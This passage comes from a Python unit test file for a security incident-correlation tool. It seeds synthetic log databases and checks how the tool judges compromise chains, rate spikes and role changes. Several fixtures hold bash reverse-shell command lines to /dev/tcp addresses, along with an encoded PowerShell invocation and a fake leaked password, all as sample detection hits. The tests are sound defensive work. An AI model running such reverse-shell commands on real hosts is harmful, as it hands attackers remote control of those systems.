                "target_host": "wkstn01.example", "kind": "logon", "account": "CORP\\user_comp",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.93", "src_ip": "198.51.100.93", "src_host": "", "os_user": "",
                "via": "Kerberos", "logon_id": "0x301", "raw": "",
            }),
            (t0 + 60.0, "rc_rst", {
                "t": t0 + 60.0, "sourcetype": "XmlWinEventLog:Security", "host": "dc01.example",
                "target_host": "dc01.example", "kind": "account", "account": "CORP\\user_comp",
                "target": "CORP", "code": "4724 0x0", "result": "success", "meaning": "password reset",
                "ip": "", "src_ip": "", "src_host": "", "os_user": "", "via": "", "logon_id": "", "raw": "",
            }),
            (t0 + 300.0, "rc_post_new", {
                "t": t0 + 300.0, "sourcetype": "XmlWinEventLog:Security", "host": "app07.example",
                "target_host": "app07.example", "kind": "logon", "account": "CORP\\user_comp",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.94", "src_ip": "198.51.100.94", "src_host": "", "os_user": "",
                "via": "NTLM", "logon_id": "0x302", "raw": "",
            }),
        ]
        blob = zlib.compress("\n".join(json.dumps([t, k, e]) for t, k, e in rows).encode("utf-8"))
        with con:
            con.execute("INSERT INTO auth_block (run, tmin, tmax, n, data) VALUES (?, ?, ?, ?, ?)",
                        ("seeds/01_c/raw/win__sec", t0 - 3600.0, t0 + 300.0, len(rows), blob))
            con.execute("INSERT INTO anom_run VALUES (?, 'app', 'log')", ("seeds/01_c/raw/app__log",))
            con.execute("INSERT INTO anom_run VALUES (?, 'os', 'audit')", ("seeds/01_c/raw/os__audit",))
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"rc_cred", "seeds/01_c/raw/app__log", t0, "app", "log", "wkstn01.example", "leak.secret",
                 "user=CORP\\user_comp password=CompPass99! host=wkstn01.example"),
            )
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"rc_exec", "seeds/01_c/raw/os__audit", t0 + 420.0, "os", "audit", "app07.example", "win.encoded_ps",
                 'EventCode=1 User=CORP\\user_comp Computer=app07.example Image=powershell.exe CommandLine="powershell -enc SQBFAFgA"'),
            )
            con.execute("INSERT INTO pt VALUES (?, '', 4, ?, ?)", ("seeds/01_c/raw/win__sec", t0 - 3600.0, t0 + 300.0))
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/01_c/raw/os__audit", t0 + 420.0, t0 + 420.0))
        con.close()

        res, model, _, _ = incident.prepare(ed)
        workspace.save(ed, res, model, title="Reset New Host + Exec")
        snap = workspace.read(ed)
        beh = snap.get("behaviour") or {}
        self.assertEqual(beh.get("verdict"), "lead", f"corroborated post-reset must lead as compromise: {beh}")
        self.assertEqual((beh.get("lead") or {}).get("kind"), "compromise")
        self.assertGreaterEqual((beh.get("lead") or {}).get("independent_sources", 0), 2)
        ro = behaviour.read_behaviour_ro(dbp)
        ben = next(e for e in ro["explanations"] if e["kind"] == "benign")
        self.assertEqual(ben["verdict"], "eliminated")

    def test_24_1893g_same_totals_different_order_and_roles_give_different_findings(self):
        """18.93 (3g): Identical event totals in a different order and with different directional roles
        MUST produce different behavioural findings (role_change and novel_transition)."""
        from voyager import mapper_store
        from voyager.analyzers.incident import behaviour, temporal

        def _build_case(flip_role: bool, novel_order: bool):
            tmp = tempfile.mkdtemp()
            self.addCleanup(shutil.rmtree, tmp, True)
            ed = Path(tmp) / "entities"
            ed.mkdir(parents=True)
            dbp = ed / "mapper.db"
            con = sqlite3.connect(dbp)
            con.executescript(mapper_store.SCHEMA)
            t_cut = 1700250000.0
            b_cut = int(t_cut // 60) * 60
            run_id = "seeds/01_g/raw/os__audit"
            # Identical totals: 3 of sig_A and 3 of sig_B in kind_bin, 6 total bins before b_cut
            sigs = ["sig_A", "sig_A", "sig_A", "sig_B", "sig_B", "sig_B"] if novel_order else [
                "sig_A", "sig_B", "sig_A", "sig_B", "sig_A", "sig_B"
            ]
            # Wait: for novel_order, last prior is sig_B and current episode is sig_A (transition B->A NEVER seen!).
            # For steady_order, prior transitions include (sig_A, sig_B) and (sig_B, sig_A), so B->A WAS seen!
            with con:
                for i, sg in enumerate(sigs):
                    bp = b_cut - (6 - i) * 600
                    con.execute("INSERT INTO ent_bin VALUES (?, '', 'host', 'srv01.example', ?, 2)", (run_id, bp))
                    con.execute("INSERT INTO kind_bin VALUES (?, '', ?, ?, 2)", (run_id, sg, bp))
                    con.execute("INSERT INTO ent_kind_bin VALUES (?, '', 'srv01.example', ?, ?, 2)", (run_id, sg, bp))
                    if flip_role:
                        # srv01.example was ONLY a destination before cut; now it initiates to db01.example!
                        con.execute("INSERT INTO dir_bin VALUES ('wkstn01.example', 'srv01.example', 'conn', ?, '', ?, 2)", (run_id, bp))
                    else:
                        # srv01.example already initiated to db01.example before cut!
                        con.execute("INSERT INTO dir_bin VALUES ('srv01.example', 'db01.example', 'conn', ?, '', ?, 2)", (run_id, bp))
                # Current episode bin has sig_A
                con.execute("INSERT INTO kind_bin VALUES (?, '', 'sig_A', ?, 1)", (run_id, b_cut))
            con.close()

            ev_m = {
                "anchor_id": "O1",
                "observations": [
                    {"obs_id": "O1", "kind": "logon", "subject_typ": "host", "subject_val": "srv01.example",
                     "target_typ": "host", "target_val": "db01.example", "host": "db01.example",
                     "source": "os · audit", "time_kind": "point", "t0": t_cut, "t1": t_cut,
                     "outcome": temporal.OUTCOME_EFFECT, "summary": "conn"},
                ],
                "aliases": [], "links": [],
                "inference": {"hypotheses": {}, "paths": [], "post_reset_uses": [], "search_incomplete": False},
            }
            out = behaviour.build_behaviour_and_hypotheses(
                ed, {}, {"steps": [], "context": [], "creds": []}, ev_m,
                {"episodes": [{"id": "E1", "t": t_cut, "t1": t_cut + 60.0, "key_entities": ["srv01.example"],
                               "hosts": ["db01.example"], "kind_sigs": ["sig_A"]}]},
            )
            row = next(r for r in out["behaviour"] if r["entity_val"].lower() == "srv01.example")
            return row, json.loads(row["meta_json"])

        r_steady, m_steady = _build_case(flip_role=False, novel_order=False)
        r_changed, m_changed = _build_case(flip_role=True, novel_order=True)
        self.assertFalse(m_steady.get("role_change"), f"steady role must NOT flag role_change: {m_steady}")
        self.assertTrue(m_changed.get("role_change"), f"flipped role MUST flag role_change: {m_changed}")
        self.assertFalse(m_steady.get("novel_transition"), f"seen transition must NOT flag novel_transition: {m_steady}")
        self.assertTrue(m_changed.get("novel_transition"), f"unseen transition MUST flag novel_transition: {m_changed}")
        self.assertNotEqual(r_steady["plain_summary"], r_changed["plain_summary"])

    def test_25_1893h_sudden_relationship_rate_change_flagged_stable_prior_not(self):
        """18.93 (3h): Relationship count in [cut - W, cut) vs same-length prior windows MUST flag a
        sudden rate spike and NOT flag a stable prior rate."""
        from voyager import mapper_store
        from voyager.analyzers.incident import behaviour, temporal

        def _run_rate(last_window_count: int):
            tmp = tempfile.mkdtemp()
            self.addCleanup(shutil.rmtree, tmp, True)
            ed = Path(tmp) / "entities"
            ed.mkdir(parents=True)
            dbp = ed / "mapper.db"
            con = sqlite3.connect(dbp)
            con.executescript(mapper_store.SCHEMA)
            t_cut = 1700260000.0
            b_cut = int(t_cut // 60) * 60
            run_id = "seeds/01_h/raw/net__fw"
            W = 300  # 5-minute episode window
            with con:
                # 6 stable prior windows [cut - 7W, cut - W): 2 events each
                for w_i in range(2, 8):
                    bw = b_cut - w_i * W
                    con.execute("INSERT INTO ent_bin VALUES (?, '', 'account', 'corp\\svc_r', ?, 2)", (run_id, bw))
                    con.execute("INSERT INTO co_bin VALUES ('app01.example', 'corp\\svc_r', ?, '', ?, 2)", (run_id, bw))
                # Current comparison window [cut - W, cut): last_window_count events
                con.execute("INSERT INTO ent_bin VALUES (?, '', 'account', 'corp\\svc_r', ?, ?)", (run_id, b_cut - 60, last_window_count))
                con.execute("INSERT INTO co_bin VALUES ('app01.example', 'corp\\svc_r', ?, '', ?, ?)", (run_id, b_cut - 60, last_window_count))
            con.close()
            ev_m = {
                "anchor_id": "R1",
                "observations": [
                    {"obs_id": "R1", "kind": "logon", "subject_typ": "account", "subject_val": "CORP\\svc_r",
                     "target_typ": "host", "target_val": "app01.example", "host": "app01.example",
                     "source": "net · fw", "time_kind": "point", "t0": t_cut, "t1": t_cut + W,
                     "outcome": temporal.OUTCOME_EFFECT, "summary": "logon"},
                ],
                "aliases": [], "links": [],
                "inference": {"hypotheses": {}, "paths": [], "post_reset_uses": [], "search_incomplete": False},
            }
            out = behaviour.build_behaviour_and_hypotheses(
                ed, {}, {"steps": [], "context": [], "creds": []}, ev_m,
                {"episodes": [{"id": "E1", "t": t_cut, "t1": t_cut + W, "key_entities": ["CORP\\svc_r"], "hosts": ["app01.example"]}]},
            )
            row = next(r for r in out["behaviour"] if r["entity_val"].lower() == "corp\\svc_r")
            return row, json.loads(row["meta_json"])

        r_stable, m_stable = _run_rate(2)
        r_spike, m_spike = _run_rate(25)
        self.assertFalse(m_stable.get("rate_change"), f"stable prior rate must NOT flag rate_change: {m_stable}")
        self.assertTrue(m_spike.get("rate_change"), f"sudden rate jump (25 vs 2) MUST flag rate_change: {m_spike}")
        self.assertIn("rate", r_spike["plain_summary"].lower())

    def test_26_1893i_no_future_leakage_role_sequence_rate_and_calibration_gap_v64(self):
        """18.93 (3i + 4 + REPORT_VERSION 64):
          - Adding future events after cut in ent_bin, co_bin, dir_bin, kind_bin changes NOTHING before cut.
          - Calibration gap is recorded once in Scope and in ev_explanation, with no probability language.
          - REPORT_VERSION >= 64 (stored v63 rejected)."""
        from voyager import mapper_store
        from voyager.analyzers import incident
        from voyager.analyzers.incident import behaviour, temporal
        from app.services import workbench as wb

        def _run_with_future(add_future: bool):
            tmp = tempfile.mkdtemp()
            self.addCleanup(shutil.rmtree, tmp, True)
            ed = Path(tmp) / "entities"
            ed.mkdir(parents=True)
            dbp = ed / "mapper.db"
            con = sqlite3.connect(dbp)
            con.executescript(mapper_store.SCHEMA)
            t_cut = 1700270000.0
            b_cut = int(t_cut // 60) * 60
            run_id = "seeds/01_i/raw/win__sec"
            with con:
                for i in range(1, 7):
                    bp = b_cut - i * 300
                    con.execute("INSERT INTO ent_bin VALUES (?, '', 'host', 'srv01.example', ?, 2)", (run_id, bp))
                    con.execute("INSERT INTO co_bin VALUES ('db01.example', 'srv01.example', ?, '', ?, 2)", (run_id, bp))
                    con.execute("INSERT INTO dir_bin VALUES ('wkstn01.example', 'srv01.example', 'conn', ?, '', ?, 2)", (run_id, bp))
                    con.execute("INSERT INTO kind_bin VALUES (?, '', ?, ?, 2)", (run_id, "sig_A" if i > 3 else "sig_B", bp))
                    con.execute("INSERT INTO ent_kind_bin VALUES (?, '', 'srv01.example', ?, ?, 2)", (run_id, "sig_A" if i > 3 else "sig_B", bp))
                if add_future:
                    for j in range(1, 20):
                        bf = b_cut + j * 60
                        con.execute("INSERT INTO ent_bin VALUES (?, '', 'host', 'srv01.example', ?, 500)", (run_id, bf))
                        con.execute("INSERT INTO co_bin VALUES ('db01.example', 'srv01.example', ?, '', ?, 500)", (run_id, bf))
                        con.execute("INSERT INTO dir_bin VALUES ('srv01.example', 'db01.example', 'conn', ?, '', ?, 500)", (run_id, bf))
                        con.execute("INSERT INTO kind_bin VALUES (?, '', 'sig_B', ?, 500)", (run_id, bf))
                        con.execute("INSERT INTO kind_bin VALUES (?, '', 'sig_A', ?, 500)", (run_id, bf + 60))
                        con.execute("INSERT INTO ent_kind_bin VALUES (?, '', 'srv01.example', 'sig_B', ?, 500)", (run_id, bf))
                        con.execute("INSERT INTO ent_kind_bin VALUES (?, '', 'srv01.example', 'sig_A', ?, 500)", (run_id, bf + 60))
            con.close()
            ev_m = {
                "anchor_id": "I1",
                "observations": [
                    {"obs_id": "I1", "kind": "logon", "subject_typ": "host", "subject_val": "srv01.example",
                     "target_typ": "host", "target_val": "db01.example", "host": "db01.example",
                     "source": "win · sec", "time_kind": "point", "t0": t_cut, "t1": t_cut + 300.0,
                     "outcome": temporal.OUTCOME_EFFECT, "summary": "conn"},
                ],
                "aliases": [], "links": [],
                "inference": {"hypotheses": {}, "paths": [], "post_reset_uses": [], "search_incomplete": False},
            }
            return behaviour.build_behaviour_and_hypotheses(
                ed, {}, {"steps": [], "context": [], "creds": []}, ev_m,
                {"episodes": [{"id": "E1", "t": t_cut, "t1": t_cut + 300.0, "key_entities": ["srv01.example"],
                               "hosts": ["db01.example"], "kind_sigs": ["sig_B"]}]},
            )

        out_base = _run_with_future(False)
        out_fut = _run_with_future(True)
        self.assertEqual(out_base["behaviour"], out_fut["behaviour"],
                         "future events after cut MUST NOT change role, sequence, rate, or behaviour before cut!")

        # (4) Calibration gap explicitly recorded once in Scope and in ev_explanation, no probability language
        cal = behaviour.CALIBRATION_NOTE.lower()
        self.assertIn("not calibrated", cal)
        self.assertIn("gap", cal)
        self.assertNotIn("calibrated probability", cal)
        scope_items = incident.scope({"period": [1700260000.0, 1700270000.0], "series": {}}, {"steps": [], "context": [], "creds": []})
        cal_rows = [(k, v) for k, v in scope_items if "calibration" in k.lower()]
        self.assertEqual(len(cal_rows), 1, f"Calibration gap must appear once in Scope: {cal_rows}")
        self.assertIn("not calibrated", cal_rows[0][1].lower())
        self.assertIn("gap", cal_rows[0][1].lower())
        for e in out_base["explanations"]:
            self.assertIn("not calibrated", e["calibration_note"].lower())
            self.assertIn("gap", e["calibration_note"].lower())

        # REPORT_VERSION >= 64 rejects stored v63 report
        self.assertGreaterEqual(incident.REPORT_VERSION, 64)
        tmp_v63 = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp_v63, True)
        inv_v63 = Path(tmp_v63) / "v63"
        ed_v63 = inv_v63 / "entities"
        ed_v63.mkdir(parents=True)
        published.path(ed_v63, "incident_report.html").write_text(
            '<!doctype html><meta name="voyager-report" content="63"><title>Old</title>' + (" " * 600) + "</html>",
            encoding="utf-8",
        )
        self.assertFalse(wb._report_is_valid_current(inv_v63, incident.REPORT_VERSION))

    def test_27_1894j_shared_proxy_hub_does_not_merge_isolated_actors_into_confirmed(self):
        """18.94 (1j): Two unrelated actors on different hosts, each with an effect from its own sourcetype,
        both seen with one proxy IP that has >= 8 prior neighbours in co_bin strictly before the earlier
        effect MUST stay TWO separate chains, never Confirmed/strong, with the second shown as unrelated."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import behaviour, workspace

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "hub_iso"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"hub_iso","name":"Hub Iso"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"srv01.example"},{"value":"srv02.example"}]}', encoding="utf-8")
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)

        t0 = 1700300000.0
        b0 = int(t0 // 60) * 60
        proxy_ip = "198.51.100.99"
        with con:
            # Proxy IP has 10 distinct prior neighbours (>= HUB_MIN_PRIOR_NEIGHBOURS = 8) strictly before t0
            for i in range(10):
                con.execute(
                    "INSERT INTO co_bin VALUES (?, ?, 'seeds/01_a/raw/net__proxy', '', ?, 5)",
                    (proxy_ip, f"client{i:02d}.example", b0 - 3600 + i * 60),
                )
            con.execute("INSERT INTO anom_run VALUES (?, 'os1', 'audit')", ("seeds/01_a/raw/os1__audit",))
            con.execute("INSERT INTO anom_run VALUES (?, 'os2', 'sysmon')", ("seeds/02_b/raw/os2__sysmon",))
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"hub_1", "seeds/01_a/raw/os1__audit", t0, "os1", "audit", "srv01.example", "unix.revshell",
                 f'type=EXECVE msg=audit({t0}:1): argc=3 a0="bash" a1="-i" a2=">& /dev/tcp/{proxy_ip}/4441 0>&1"'),
            )
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"hub_2", "seeds/02_b/raw/os2__sysmon", t0 + 120.0, "os2", "sysmon", "srv02.example", "unix.revshell",
                 f'type=EXECVE msg=audit({t0 + 120.0}:1): argc=3 a0="bash" a1="-i" a2=">& /dev/tcp/{proxy_ip}/4442 0>&1"'),
            )
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/01_a/raw/os1__audit", t0, t0))
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/02_b/raw/os2__sysmon", t0 + 120.0, t0 + 120.0))
        con.close()

        res, model, _, _ = incident.prepare(ed)
        workspace.save(ed, res, model, title="Shared Proxy Hub")
        snap = workspace.read(ed)
        beh = snap.get("behaviour") or {}
        lead = beh.get("lead") or {}
        self.assertEqual(lead.get("independent_sources"), 1,
                         f"shared proxy hub (>=8 prior neighbours) must NOT merge actors into 2 sources: {lead}")
        self.assertNotEqual(lead.get("confidence"), "strong",
                            f"hub-separated single-source chain must NOT be strong: {lead}")
        self.assertFalse(str(lead.get("title") or "").lower().startswith("confirmed"),
                         f"hub-separated single-source chain must NOT be Confirmed: {lead}")
        unrelated = beh.get("unrelated") or []
        self.assertEqual(len(unrelated), 1, f"second chain behind shared proxy must appear as unrelated: {beh}")
        self.assertIn("srv02.example", json.dumps(unrelated[0]).lower())
        ro = behaviour.read_behaviour_ro(dbp)
        unrel_exps = [e for e in ro["explanations"] if e["kind"] == "unrelated"]
        self.assertEqual(len(unrel_exps), 1)
        self.assertEqual(unrel_exps[0]["independent_sources"], 1)

    def test_28_1894k_non_hub_shared_ip_control_links_into_one_confirmed_chain(self):
        """18.94 (1k): Control — non-hub host (only 2 prior neighbours < HUB_MIN_PRIOR_NEIGHBOURS = 8)
        with a genuine eligible Stage C `enables` hop across two sourcetypes MUST link into ONE chain
        with 2 sources and Confirmed."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import workspace

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "nonhub_lnk"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"nonhub_lnk","name":"NonHub Link"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"hop01.example"}]}', encoding="utf-8")
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)

        t0 = 1700305000.0
        b0 = int(t0 // 60) * 60
        shared_host = "hop01.example"
        with con:
            # Only 2 prior neighbours (< 8) -> NOT shared infrastructure
            for i in range(2):
                con.execute(
                    "INSERT INTO co_bin VALUES (?, ?, 'seeds/01_a/raw/net__c2', '', ?, 2)",
                    (shared_host, f"peer{i:02d}.example", b0 - 3600 + i * 60),
                )
            con.execute("INSERT INTO anom_run VALUES (?, 'os1', 'audit')", ("seeds/01_a/raw/os1__audit",))
            con.execute("INSERT INTO anom_run VALUES (?, 'os2', 'sysmon')", ("seeds/02_b/raw/os2__sysmon",))
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"nh_1", "seeds/01_a/raw/os1__audit", t0, "os1", "audit", shared_host, "unix.revshell",
                 f'type=EXECVE msg=audit({t0}:1): argc=3 a0="bash" a1="-i" a2=">& /dev/tcp/198.51.100.98/4441 0>&1"'),
            )
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"nh_2", "seeds/02_b/raw/os2__sysmon", t0 + 120.0, "os2", "sysmon", shared_host, "win.encoded_ps",
                 f'EventCode=1 Computer={shared_host} Image=powershell.exe CommandLine="powershell -enc SQBFAFgA"'),
            )
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/01_a/raw/os1__audit", t0, t0))
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/02_b/raw/os2__sysmon", t0 + 120.0, t0 + 120.0))
        con.close()

        res, model, _, _ = incident.prepare(ed)
        workspace.save(ed, res, model, title="Non-Hub Shared Host")
        snap = workspace.read(ed)
        beh = snap.get("behaviour") or {}
        lead = beh.get("lead") or {}
        self.assertEqual(lead.get("independent_sources"), 2, f"non-hub eligible hop must link into 1 chain with 2 sources: {lead}")
        self.assertEqual(lead.get("confidence"), "strong")
        self.assertTrue(str(lead.get("title") or "").lower().startswith("confirmed"))
        self.assertEqual(beh.get("unrelated") or [], [])

    def test_29_1894l_supporting_facts_scoped_to_chain_and_uncapped(self):
        """18.94 (2l): A supporting fact from an entity outside the lead chain must NOT appear in the lead's
        reason, MUST appear in the unrelated chain's reason, and supporting facts must never be silently sliced at [:3]."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import behaviour, workspace

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "scoped_facts"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"scoped_facts","name":"Scoped Facts"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"srv01.example"},{"value":"srv02.example"}]}', encoding="utf-8")
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)

        t0 = 1700310000.0
        b0 = int(t0 // 60) * 60
        b2 = int((t0 + 120.0) // 60) * 60
        with con:
            # srv01.example (lead): completely steady prior rate (2 events per 60s window, 2 in last window) -> NO supporting facts
            for w_i in range(1, 8):
                con.execute("INSERT INTO ent_bin VALUES ('seeds/01_a/raw/os1__audit', '', 'host', 'srv01.example', ?, 2)", (b0 - w_i * 60,))
            # srv02.example (unrelated): 6 steady prior windows of 2 events, then sudden spike of 40 in [b2 - 60, b2) -> rate_change!
            for w_i in range(2, 8):
                con.execute("INSERT INTO ent_bin VALUES ('seeds/02_b/raw/os2__sysmon', '', 'host', 'srv02.example', ?, 2)", (b2 - w_i * 60,))
            con.execute("INSERT INTO ent_bin VALUES ('seeds/02_b/raw/os2__sysmon', '', 'host', 'srv02.example', ?, 40)", (b2 - 60,))

            con.execute("INSERT INTO anom_run VALUES (?, 'os1', 'audit')", ("seeds/01_a/raw/os1__audit",))
            con.execute("INSERT INTO anom_run VALUES (?, 'os2', 'sysmon')", ("seeds/02_b/raw/os2__sysmon",))
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"sf_1", "seeds/01_a/raw/os1__audit", t0, "os1", "audit", "srv01.example", "unix.revshell",
                 f'type=EXECVE msg=audit({t0}:1): argc=3 a0="bash" a1="-i" a2=">& /dev/tcp/198.51.100.85/4441 0>&1"'),
            )
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"sf_2", "seeds/02_b/raw/os2__sysmon", t0 + 120.0, "os2", "sysmon", "srv02.example", "unix.revshell",
                 f'type=EXECVE msg=audit({t0 + 120.0}:1): argc=3 a0="bash" a1="-i" a2=">& /dev/tcp/198.51.100.86/4442 0>&1"'),
            )
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/01_a/raw/os1__audit", t0, t0))
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/02_b/raw/os2__sysmon", t0 + 120.0, t0 + 120.0))
        con.close()

        res, model, _, _ = incident.prepare(ed)
        workspace.save(ed, res, model, title="Scoped Facts")
        snap = workspace.read(ed)
        beh = snap.get("behaviour") or {}
        ro = behaviour.read_behaviour_ro(dbp)
        comp_exp = next(e for e in ro["explanations"] if e["kind"] == "compromise")
        unrel_exp = next(e for e in ro["explanations"] if e["kind"] == "unrelated")

        # Lead explanation MUST NOT mention srv02.example's supporting fact!
        lead_text = (comp_exp["confidence_reason"] + " " + comp_exp["plain_summary"] + " " + comp_exp["meta_json"]).lower()
        self.assertNotIn("srv02.example", lead_text,
                         f"supporting fact from unrelated entity leaked into lead reason: {comp_exp}")
        self.assertNotIn("rate change", lead_text,
                         f"unrelated rate_change leaked into lead reason: {comp_exp}")

        # Unrelated explanation MUST carry srv02.example's rate-change supporting fact (never counted as effect)!
        unrel_text = (unrel_exp["confidence_reason"] + " " + unrel_exp["plain_summary"]).lower()
        self.assertIn("rate change", unrel_text,
                      f"unrelated chain's reason must include its own rate_change supporting fact: {unrel_exp}")
        self.assertIn("srv02.example", unrel_text)
        self.assertEqual(unrel_exp["observed_effects"], 1, "supporting fact must never be counted as an effect")
        unrel_meta = json.loads(unrel_exp["meta_json"])
        self.assertTrue(any("rate change" in s.lower() for s in unrel_meta.get("supporting_facts", ())),
                        f"unrelated meta_json must keep its own supporting_facts: {unrel_meta}")
        unrelated_ui = beh.get("unrelated") or []
        self.assertEqual(len(unrelated_ui), 1)
        self.assertIn("rate change", json.dumps(unrelated_ui[0]).lower())

    def test_30_1894m_per_entity_same_source_ordered_sequence_no_cross_entity_leak(self):
        """18.94 (3m): Two entities on the same source with different own event-kind orders:
        ONLY the entity whose own order changed is flagged; the other entity's history never triggers it.
        When per-entity kind order is unavailable for a source, emit no sequence claim and say 'not measured' in coverage."""
        from voyager import mapper_store
        from voyager.analyzers.incident import behaviour, temporal

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        ed = Path(tmp) / "entities"
        ed.mkdir(parents=True)
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)

        t_cut = 1700320000.0
        b_cut = int(t_cut // 60) * 60
        run_id = "seeds/01_m/raw/os__audit"
        # host-a: alternating sig_A, sig_B, sig_A, sig_B, sig_A, sig_B (has seen B->A before cut!)
        # host-b: monotone    sig_A, sig_A, sig_A, sig_B, sig_B, sig_B (NEVER saw B->A before cut!)
        sigs_a = ["sig_A", "sig_B", "sig_A", "sig_B", "sig_A", "sig_B"]
        sigs_b = ["sig_A", "sig_A", "sig_A", "sig_B", "sig_B", "sig_B"]
        with con:
            con.execute("INSERT INTO pt VALUES (?, '', 12, ?, ?)", (run_id, float(b_cut - 3600), t_cut))
            for i in range(6):
                bp = b_cut - (6 - i) * 600
                con.execute("INSERT INTO ent_bin VALUES (?, '', 'host', 'host-a.example', ?, 1)", (run_id, bp))
                con.execute("INSERT INTO ent_bin VALUES (?, '', 'host', 'host-b.example', ?, 1)", (run_id, bp))
                con.execute("INSERT INTO ent_kind_bin VALUES (?, '', 'host-a.example', ?, ?, 1)", (run_id, sigs_a[i], bp))
                con.execute("INSERT INTO ent_kind_bin VALUES (?, '', 'host-b.example', ?, ?, 1)", (run_id, sigs_b[i], bp))
                # Global kind_bin mixes both entities in the same bins!
                con.execute("INSERT OR IGNORE INTO kind_bin VALUES (?, '', ?, ?, 1)", (run_id, sigs_a[i], bp))
                con.execute("INSERT OR IGNORE INTO kind_bin VALUES (?, '', ?, ?, 1)", (run_id, sigs_b[i], bp))
        con.close()

        ev_m = {
            "anchor_id": "M1",
            "observations": [
                {"obs_id": "M1", "kind": "execution", "subject_typ": "host", "subject_val": "host-a.example",
                 "target_typ": "host", "target_val": "host-a.example", "host": "host-a.example",
                 "source": "os · audit", "time_kind": "point", "t0": t_cut, "t1": t_cut,
                 "outcome": temporal.OUTCOME_EFFECT, "summary": "run a"},
                {"obs_id": "M2", "kind": "execution", "subject_typ": "host", "subject_val": "host-b.example",
                 "target_typ": "host", "target_val": "host-b.example", "host": "host-b.example",
                 "source": "os · audit", "time_kind": "point", "t0": t_cut, "t1": t_cut,
                 "outcome": temporal.OUTCOME_EFFECT, "summary": "run b"},
            ],
            "aliases": [], "links": [],
            "inference": {"hypotheses": {}, "paths": [], "post_reset_uses": [], "search_incomplete": False},
        }
        out = behaviour.build_behaviour_and_hypotheses(
            ed, {}, {"steps": [], "context": [], "creds": []}, ev_m,
            {"episodes": [
                {"id": "E1", "t": t_cut, "t1": t_cut + 60.0, "key_entities": ["host-a.example"],
                 "hosts": ["host-a.example"], "kind_sigs": ["sig_A"], "source": "os · audit"},
                {"id": "E2", "t": t_cut, "t1": t_cut + 60.0, "key_entities": ["host-b.example"],
                 "hosts": ["host-b.example"], "kind_sigs": ["sig_A"], "source": "os · audit"},
            ]},
        )
        row_a = next(r for r in out["behaviour"] if r["entity_val"].lower() == "host-a.example")
        row_b = next(r for r in out["behaviour"] if r["entity_val"].lower() == "host-b.example")
        meta_a = json.loads(row_a["meta_json"])
        meta_b = json.loads(row_b["meta_json"])
        self.assertFalse(meta_a.get("novel_transition"),
                         f"host-a already saw B->A in its own history, must NOT be flagged: {meta_a}")
        self.assertTrue(meta_b.get("novel_transition"),
                        f"host-b never saw B->A in its own history, MUST be flagged: {meta_b}")

        # Source with ONLY global kind_bin (no ent_kind_bin): must NOT infer sequence, must say 'not measured' in coverage
        tmp2 = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp2, True)
        ed2 = Path(tmp2) / "entities"
